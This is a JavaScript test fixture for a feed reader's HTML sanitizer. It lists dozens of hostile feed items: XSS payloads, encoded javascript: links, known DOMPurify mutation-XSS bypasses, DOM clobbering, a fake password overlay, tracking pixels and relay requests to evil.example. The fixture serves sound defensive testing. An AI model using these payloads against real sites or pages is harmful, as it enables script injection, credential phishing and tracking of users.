// Hostile items: what feeds have been known to carry, and the tricks that have got past
// sanitizers before. Each one, if it worked, would call __hit(id) or load something from
// evil.example. Used by the tests (security/sanitize.test.js) and by spike 5 on real
// devices, through the same checks (security/checks.js).

const E = 'https://evil.example';

export const HOSTILE = [
  // Scripts, plainly
  { id: 'script', what: 'A script tag', html: `<p>Hi</p><script>__hit('script')</script>` },
  { id: 'onerror', what: 'An image that runs code when it fails to load', html: `<img src=x onerror="__hit('onerror')">` },
  { id: 'svg-onload', what: 'An SVG that runs code when it loads', html: `<svg onload="__hit('svg-onload')"></svg>` },
  { id: 'svg-script', what: 'A script inside an SVG', html: `<svg><script>__hit('svg-script')</script></svg>` },
  { id: 'body-onload', what: 'A body tag with code', html: `<body onload="__hit('body-onload')">text</body>` },
  { id: 'details', what: 'Code that runs when a section opens', html: `<details open ontoggle="__hit('details')"><summary>x</summary></details>` },
  { id: 'onclick', what: 'Code that runs on a click', html: `<div onclick="__hit('onclick')">click</div>` },
  { id: 'autofocus', what: 'A text box that runs code when focused', html: `<input autofocus onfocus="__hit('autofocus')">` },
  { id: 'marquee', what: 'An old scrolling-text tag with code', html: `<marquee onstart="__hit('marquee')">x</marquee>` },
  { id: 'media-error', what: 'Audio and video that run code on an error', html: `<audio src=x onerror="__hit('media-error')"></audio><video><source onerror="__hit('media-error')"></video>` },
  { id: 'template', what: 'A script hidden in a template', html: `<template><script>__hit('template')</script></template>` },
  { id: 'comment', what: 'Code hidden in a broken comment', html: `<!--><img src=x onerror="__hit('comment')">-->` },
  { id: 'textarea', what: 'Code inside a text box', html: `<textarea><img src=x onerror="__hit('textarea')"></textarea>` },
  { id: 'unknown-scheme', what: 'An image address with an odd scheme', html: `<img src="x:y" onerror="__hit('unknown-scheme')">` },

  // Links and addresses that run code
  { id: 'js-link', what: 'A javascript: link', html: `<a href="javascript:__hit('js-link')">x</a>` },
  { id: 'js-link-tab', what: 'A javascript: link with a hidden tab', html: `<a href="jav&#x09;ascript:__hit('js-link-tab')">x</a>` },
  { id: 'js-link-entity', what: 'A javascript: link written in character codes', html: `<a href="&#106;&#97;vascript:__hit('js-link-entity')">x</a>` },
  { id: 'js-link-space', what: 'A javascript: link with leading space and a line break', html: `<a href=" java\nscript:__hit('js-link-space')">x</a>` },
  { id: 'vbscript', what: 'A vbscript: link', html: `<a href="vbscript:msgbox(1)">x</a>` },
  { id: 'data-link', what: 'A link to a page written into the address', html: `<a href="data:text/html;base64,PHNjcmlwdD5wYXJlbnQuX19oaXQoJ2RhdGEtbGluaycpPC9zY3JpcHQ+">x</a>` },
  { id: 'svg-link', what: 'A javascript: link inside an SVG', html: `<svg><a xlink:href="javascript:__hit('svg-link')"><text x="0" y="20">x</text></a></svg>` },
  { id: 'math-link', what: 'A javascript: link inside MathML', html: `<math><mi xlink:href="javascript:__hit('math-link')">x</mi></math>` },
  { id: 'srcset-js', what: 'An image source list with a javascript: entry', html: `<img srcset="${E}/a.jpg 1x, javascript:__hit('srcset-js') 2x">` },
  { id: 'meta-refresh', what: 'A page refresh to a javascript: address', html: `<meta http-equiv="refresh" content="0;url=javascript:__hit('meta-refresh')">` },
  { id: 'base', what: 'A base tag that would redirect every relative link', html: `<base href="${E}/"><a href="/x">x</a>` },

  // Frames, plugins and forms
  { id: 'iframe-js', what: 'A frame with a javascript: address', html: `<iframe src="javascript:parent.__hit('iframe-js')"></iframe>` },
  { id: 'srcdoc', what: 'A frame with a page written into it', html: `<iframe srcdoc="<script>parent.__hit('srcdoc')</script>"></iframe>` },
  { id: 'object', what: 'A plugin object', html: `<object data="javascript:__hit('object')"></object><object data="${E}/x.swf"></object>` },
  { id: 'embed', what: 'An embedded page', html: `<embed src="data:text/html,<script>parent.__hit('embed')</script>">` },
  { id: 'form', what: 'A form that runs code when sent', html: `<form action="javascript:__hit('form')"><input name=q><button>Go</button></form>` },
  { id: 'formaction', what: 'A button that sends a form somewhere else', html: `<form><button formaction="javascript:__hit('formaction')">Go</button></form>` },
  { id: 'isindex', what: 'An obsolete search box', html: `<isindex action="javascript:__hit('isindex')" type=image>` },

  // Tricks that fooled sanitizers before (mutation XSS)
  { id: 'mxss-noscript', what: 'Code hidden in a noscript attribute', html: `<noscript><p title="</noscript><img src=x onerror=__hit('mxss-noscript')>"></noscript>` },
  { id: 'mxss-svg-style', what: 'DOMPurify 2.0.0 bypass (SVG and style)', html: `<svg></p><style><a id="</style><img src=1 onerror=__hit('mxss-svg-style')>">` },
  { id: 'mxss-math', what: 'DOMPurify 2.0.17 bypass (forms and MathML)', html: `<form><math><mtext></form><form><mglyph><style></math><img src onerror=__hit('mxss-math')>` },
  { id: 'mxss-table', what: 'MathML, table and style mix', html: `<math><mtext><table><mglyph><style><img src=x onerror=__hit('mxss-table')>` },
  { id: 'mxss-select', what: 'A style tag inside a select', html: `<select><style></select><img src=x onerror=__hit('mxss-select')></style>` },

  // Taking over names the app uses (DOM clobbering)
  { id: 'clobber', what: 'Elements named after page properties', html: `<img name="getElementById"><form id="__hit"></form><a id="location" href="${E}/">x</a><img name="cookie">` },

  // Styles: tracking, and covering the app with a fake screen
  { id: 'style-tag', what: 'A style sheet that loads from another site', html: `<style>@import '${E}/x.css'; body { background: url(${E}/style.gif) }</style><p>x</p>` },
  { id: 'style-attr', what: 'An inline style that loads an image', html: `<div style="background:url(${E}/attr.gif)">x</div>` },
  { id: 'overlay', what: 'A fake sign-in box covering the screen', html: `<div style="position:fixed;inset:0;z-index:99999;background:#fff">Your Dropbox sign-in expired. Enter your password:</div>` },
  { id: 'link-css', what: 'A linked style sheet', html: `<link rel="stylesheet" href="${E}/linked.css">` },

  // Tracking
  { id: 'pixel', what: 'A 1×1 tracking pixel', html: `<p>x</p><img src="${E}/open.gif?u=123" width="1" height="1">` },
  { id: 'pixel-feedburner', what: 'A FeedBurner tracking image', html: `<img src="https://feeds.feedburner.com/~r/example/~4/abcdef" height="1" width="1" alt="">` },
  { id: 'pixel-medium', what: "Medium's read-tracking image", html: `<img src="https://medium.com/_/stat?event=post.clientViewed&postId=1" width="1" height="1" alt="">` },
  { id: 'pixel-wp', what: "WordPress's stats image", html: `<img src="https://pixel.wp.com/b.gif?host=example.com&blog=1&post=2" alt="">` },
  { id: 'utm', what: 'A link full of tracking parameters', html: `<a href="https://example.com/story?id=3&utm_source=feed&utm_medium=rss&fbclid=abc">story</a>` },
  { id: 'picture', what: 'Responsive images from another site', html: `<picture><source srcset="${E}/a.webp 1x, ${E}/b.webp 2x" type="image/webp"><img src="${E}/a.jpg" alt="x"></picture>` },
  { id: 'poster', what: 'A video that plays itself, with a poster image', html: `<video src="${E}/v.mp4" poster="${E}/poster.jpg" autoplay></video>` },

  // Pointing back into Seymour (the relay)
  { id: 'own-relay-img', what: 'An image that would make Seymour fetch for it', html: `<img src="/api/fetch?url=${encodeURIComponent(`${E}/via-relay.gif`)}">` },
  { id: 'own-relay-link', what: 'A link that would open a page through Seymour', html: `<a href="/api/fetch?url=${encodeURIComponent(`${E}/page.html`)}">x</a>` },

  // Embeds: allowed, but turned into links
  { id: 'youtube', what: 'An embedded YouTube video', html: `<iframe width="560" height="315" src="https://www.youtube.com/embed/M7lc1UVf-VE" allowfullscreen></iframe>` },
  { id: 'vimeo', what: 'An embedded Vimeo video', html: `<iframe src="https://player.vimeo.com/video/76979871"></iframe>` },
  { id: 'target', what: 'A link that replaces Seymour instead of opening a tab', html: `<a href="https://example.com/" target="_self">x</a>` },
];

// An item with everything a real one may have, all of which must survive.
export const RICH = {
  base: 'https://blog.example.com/2026/10/post/',
  html: `
<h2>Heading</h2>
<p>Text with <b>bold</b>, <em>emphasis</em>, <code>code</code>, <a href="../other/">a relative link</a> and a
<a href="#fn1">footnote</a>.</p>
<blockquote><p>A quote.</p></blockquote>
<ul><li>One</li><li>Two</li></ul>
<ol start="3"><li>Three</li></ol>
<pre><code>let x = 1;</code></pre>
<figure><img src="images/photo.jpg" srcset="images/photo-2x.jpg 2x, images/photo-w,400.jpg 400w" alt="A photo" width="800" height="600"><figcaption>A caption</figcaption></figure>
<table><caption>Results</caption><thead><tr><th scope="col">A</th></tr></thead><tbody><tr><td colspan="2">1</td></tr></tbody></table>
<details><summary>More</summary><p>Hidden text</p></details>
<audio src="https://media.example.com/episode.mp3" controls></audio>
<p><a href="https://youtu.be/M7lc1UVf-VE">A YouTube link</a></p>
<ol><li id="fn1">The footnote.</li></ol>
<p><img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" alt="inline" width="10" height="10"></p>`,
};
